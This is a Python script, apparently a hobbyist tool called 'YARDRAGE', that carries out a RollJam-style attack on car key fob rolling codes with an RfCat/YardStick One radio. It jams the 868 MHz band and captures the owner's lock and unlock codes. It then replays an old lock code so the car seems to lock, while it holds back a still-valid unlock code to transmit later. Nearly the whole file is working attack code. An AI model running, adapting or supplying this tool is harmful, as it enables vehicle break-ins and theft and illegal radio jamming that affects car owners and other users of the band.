#!/usr/bin/python
# -*- coding: utf-8 -*-

##########################################
#   ----------Y A R D R A G E----------  #
#   Author: Gon Nespral (@gonespral)     #
#   MY OWN METHOD FOR BYPASSING ROLL     #
#   ING CODES. SAMY IS MY HERO           #
##########################################

import numpy
import scipy.signal
import sys
import os
from rflib import *
import time
from RESOURCES import ascii_art

#CONFIG
freq = 868.4e6 #Hz
jam_freq = 868.23e6 #Hz
#default_baud_rate = 10700 #Symbols/second
jam_baud_rate = 2400
packet_length = 160 #Bits
repeat = 20
max_samples = 1000000
debug = True
super_debug = False #Lots of ugly output
file_size_tresh = 135e3
preamble = "11111111100000"
unlock_command = "10110"
lock_command = "11001"
samp_rate = 4e6 #From the gnuradio samples

#DON'T TOUCH THIS
d = RfCat()
char_limit = 256
tau = numpy.pi * 2
directory = '.'
d.setMaxPower()
RED = "\033[1;31m"
GREEN = "\033[0;32m"
RESET = "\033[0;0m"

os.system("rm file*")

def print_config():
    print "[!] Make sure rx.py is running and producing raw data"
    print "[?] Freq: " + str(freq) + "Hz"
    print "[?] BaudRate: " + "AUTOMATIC"
    print "[?] PktLen: " + str(packet_length)
    print "[?] Debug: " + str(debug)
    print "[?] Super Debug: " + str(super_debug)
    print "[?] Repeat: " + str(repeat)
    print "[?] Unlock Seq: " + unlock_command
    print "[?] Lock Seq: " + lock_command

def find_clock_frequency(spectrum):
    maxima = scipy.signal.argrelextrema(spectrum, numpy.greater_equal)[0]
    while maxima[0] < 2:
        maxima = maxima[1:]
    if maxima.any():
        threshold = max(spectrum[2:-1]) * 0.8
        indices_above_threshold = numpy.argwhere(spectrum[maxima] > threshold)
        return maxima[indices_above_threshold[0]]
    else:
        return 0

def midpoint(a):
    mean_a = numpy.mean(a)
    mean_a_greater = numpy.ma.masked_greater(a, mean_a)
    high = numpy.ma.median(mean_a_greater)
    mean_a_less_or_equal = numpy.ma.masked_array(a, ~mean_a_greater.mask)
    low = numpy.ma.median(mean_a_less_or_equal)
    return (high + low) / 2

def wpcr(a):
    if len(a) < 4:
        return []
    b = (a > midpoint(a)) * 1.0
    d = numpy.diff(b)**2
    if len(numpy.argwhere(d > 0)) < 2:
        return []
    f = scipy.fft(d, len(a))
    p = find_clock_frequency(abs(f))
    if p == 0:
        return []
    cycles_per_sample = (p * 1.0) / len(f)
    clock_phase = 0.5 + numpy.angle(f[p]) / (tau)
    if clock_phase <= 0.5:
        clock_phase += 1
    symbols = []
    for i in range(len(a)):
        if clock_phase >= 1:
            clock_phase -= 1
            symbols.append(a[i])
        clock_phase += cycles_per_sample
    if super_debug:
        print("[*] peak frequency index: %d / %d" % (p, len(f)))
        print("[*] samples per symbol: %f" % (1.0 / cycles_per_sample))
        print("[*] clock cycles per sample: %f" % (cycles_per_sample))
        print("[*] clock phase in cycles between 1st and 2nd samples: %f" %
              (clock_phase))
        print("[*] clock phase in cycles at 1st sample: %f" %
              (clock_phase - cycles_per_sample / 2))
        print("[*] symbol count: %d" % (len(symbols))) + "\n"
    data_list = [symbols, (1.0 / cycles_per_sample)]
    return data_list

def slice_bits(symbols):
    symbols_average = numpy.average(symbols)
    bits = (symbols >= symbols_average)
    return numpy.array(bits, dtype=numpy.uint8)

def get_between_substring(string, first, last ):
    try:
        start = string.index( first ) + len( first )
        end = string.index( last, start )
        return str(preamble) + str(string[start:end])
    except ValueError:
        return ""

def get_baud_rate(samp_rate, samp_symb):
    baud_rate = (samp_rate/samp_symb)
    return baud_rate

def get_average_baud_rate(baud_rate_list):
    val = 0
    for i in baud_rate_list:
        val = val + i
    val = ((val/len(baud_rate_list))*1000)/2
    return val

def rfcat_setup(baud_rate):
    if debug:
        print "[*] RFcat setup : " + str(freq) + "Hz : MOD_2FSK : " + str(baud_rate)
    d.setFreq(freq)
    d.setMdmModulation(MOD_2FSK)
    if baud_rate == False:
        d.setMdmDRate(default_baud_rate)
    else:
        d.setMdmDRate(baud_rate)

def organise_binary(data):
    final_data = []
    for i in data:
        final_data.append(str(i))
    final_data = ''.join(final_data)
    return final_data

def organise_hex(final_data):
    while True:
        if len(final_data) % 8 == 0:
            break
        final_data = final_data + "0"
    datahex = hex(int(str(final_data), 2))
    newhex = [datahex[i:i + 2] for i in range(0, len(datahex), 2)]
    for index, item in enumerate(newhex):
        newitem = r'\x' + item
        newhex[index] = newitem
    newhex = ''.join(newhex)
    newhex = newhex.split('0x')[1]
    if '\\' in newhex[-3:]:
        newhex = newhex[:-3]
    return newhex

def jam():
    d.setMdmModulation(MOD_ASK_OOK)
    d.setFreq(jam_freq)
    d.makePktFLEN(0)
    d.setMdmDRate(jam_baud_rate)
    d.setModeTX()
    print GREEN + "[!] JAMMIN'" + RESET

def stop_jam():
    d.setModeIDLE()
    print GREEN + "[!] STOPPED JAMMIN'" + RESET

def filter_data():
    while True:
        dir = os.listdir(directory)
        for i in dir:
            if '.dat' in i and os.path.getsize(str(i)) >= file_size_tresh:
                if super_debug:
                    print "[!] Testing: " + str(i)
                all_data = test(i)
                data = all_data[0]
                samp_symb = all_data[1]
                if preamble in data and len(data) >= 174:
                    if super_debug:
                        print "[-] Preamble detected"
                    	print data
                    data = get_between_substring(data, preamble, preamble)
                    os.remove(i)
                    data_list = [data, samp_symb]
                    return data_list
                else:
                    os.remove(i)

def test(i):
    time.sleep(0.1)
    samples = numpy.fromfile(i, dtype=numpy.float32)
    all_data = wpcr(samples)
    symbols = all_data[0]
    samp_symb = all_data[1]
    bits = slice_bits(symbols)
    data = (list(bits))
    data = organise_binary(data)
    data_list = [data, samp_symb]
    return data_list

def gethex(final_data):
    final_data = "111111111111111111111111111111111111111111111111111111111111110101010101010101010" + (
        str(final_data) * 10)
    hex = organise_hex(final_data)
    return hex

def start():
    print_config()
    lock_code = ""
    unlock_code = ""
    raw_input("\n[!] [enter] to begin")
    jam()
    baud_rate_list = []
    #ACTUAL ATTACK:
    os.system("rm file*")
    while True:
        all_final_data = filter_data()
        final_data = all_final_data[0]
        baud_rate_list.append(all_final_data[1][0])
        command = str((final_data.split(final_data[:37])[1])[:5])
        if command == lock_command:
            print "[!] Storing lock code"
            print "[~] " + final_data
            lock_code = final_data
            break
    while True:
        all_final_data = filter_data()
        final_data = all_final_data[0]
        baud_rate_list.append(all_final_data[1][0])
        command = str((final_data.split(final_data[:37])[1])[:5])
        if command == lock_command:
            print "[!] Storing lock code"
            print "[~] " + final_data
            lock_code = final_data
        elif command == unlock_command:
            print RED + "[!] ARMED - unlock code captured" + RESET
            print "[~] " + final_data
            unlock_code = final_data
            break
    while True:
        all_final_data = filter_data()
        final_data = all_final_data[0]
        baud_rate_list.append(all_final_data[1][0])
        command = str((final_data.split(final_data[:37])[1])[:5])
        if command == lock_command:
            print "[!] Target attempting lock"
            stop_jam()
            if super_debug:
                time.sleep(1)
            baud_rate = get_average_baud_rate(baud_rate_list)
            rfcat_setup(baud_rate)
            hex = gethex(lock_code)
            print "[!] Transmitting old lock code"
            for i in range(repeat):
                exec ("d.RFxmit(\"" + hex + "\")")
            print "[!] Unlock code still valid"
            jam()
            break
        elif command == unlock_command:
            print RED + "[!] REARMING - unlock code captured" + RESET
            print "[~] " + final_data
            unlock_code = final_data
    hex = gethex(unlock_code)
    if debug:
        print "\n[*] TX data : "
        print unlock_code + "\n"
        print "[*] Hex : "
        print hex + "\n"
    first_iter = True
    baud_rate = get_average_baud_rate(baud_rate_list)
    rfcat_setup(baud_rate)
    while True:
        raw_input("[~] Enter to TX")
        if first_iter == True:
            stop_jam()
            time.sleep(0.5)
        for i in range(repeat/4):
            exec ("d.RFxmit(\"" + hex + "\")")
        first_iter = False

if __name__ in '__main__':
    try:
        ascii_art.title()
        start()
    except KeyboardInterrupt:
        print ""
        stop_jam()
        os.system('rm file*')
        print "[!] You may want to unplug the YS1, in case it's still jamming..."
        exit()
